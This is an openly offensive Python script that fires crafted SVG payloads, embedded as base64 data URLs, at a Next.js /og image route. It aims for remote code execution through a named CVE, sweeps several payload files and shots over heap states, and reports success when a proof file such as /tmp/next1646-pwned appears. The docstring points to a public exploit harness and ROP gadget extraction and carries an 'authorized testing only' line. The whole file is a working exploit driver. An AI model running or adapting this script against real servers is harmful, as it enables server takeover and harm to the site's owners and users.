#!/usr/bin/env python3
"""fire — drive nextstrike-og payloads at a live Next.js /og route.

Sweeps payload pads against the victim's ImageResponse route (POST /og with an
attacker-controlled image URL) and reports when the out-of-band marker
appears. Payloads are generated with the public harness from
lion9453/CVE-2026-96889-nextjs-rce (exploit.mjs), after extracting the ROP
table for the target's node build with harness/find-gadgets.py.

Standard library only. Authorized testing only.
"""

import argparse
import base64
import glob
import json
import os
import sys
import time
import urllib.request

MARKER = "/tmp/next1646-pwned"


def fire(base, path, payload, timeout):
    img = "data:image/svg+xml;base64," + base64.b64encode(payload).decode()
    req = urllib.request.Request(
        base.rstrip("/") + path,
        data=json.dumps({"img": img}).encode(),
        headers={"Content-Type": "application/json"},
    )
    try:
        resp = urllib.request.urlopen(req, timeout=timeout)
        return resp.status
    except Exception as exc:
        return type(exc).__name__


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("url", help="target base URL, e.g. http://127.0.0.1:3400")
    parser.add_argument("--path", default="/og", help="ImageResponse route (default: /og)")
    parser.add_argument("--payloads", default=None, help="payload glob (default: payloads/*.svg)")
    parser.add_argument("--marker", default=MARKER, help="out-of-band proof file to watch")
    parser.add_argument("--shots", type=int, default=2, help="shots per payload (fresh + cached heap states)")
    parser.add_argument("--timeout", type=float, default=30.0)
    args = parser.parse_args()

    here = os.path.dirname(os.path.abspath(__file__))
    pattern = args.payloads or os.path.join(here, "public", "*.svg")
    files = sorted(glob.glob(pattern))
    if not files:
        parser.error(f"no payloads match {pattern}")

    try:
        os.remove(args.marker)
    except OSError:
        pass

    for name in files:
        payload = open(name, "rb").read()
        for shot in range(1, args.shots + 1):
            status = fire(args.url, args.path, payload, args.timeout)
            if os.path.exists(args.marker):
                print(f"[+] {os.path.basename(name)} shot {shot}: command executed on the server")
                return 0
            print(f"[-] {os.path.basename(name)} shot {shot}: {status}")
            time.sleep(0.2)

    print("[-] no execution on this heap layout; sweep more pads or restart the worker")
    return 1


if __name__ == "__main__":
    sys.exit(main())
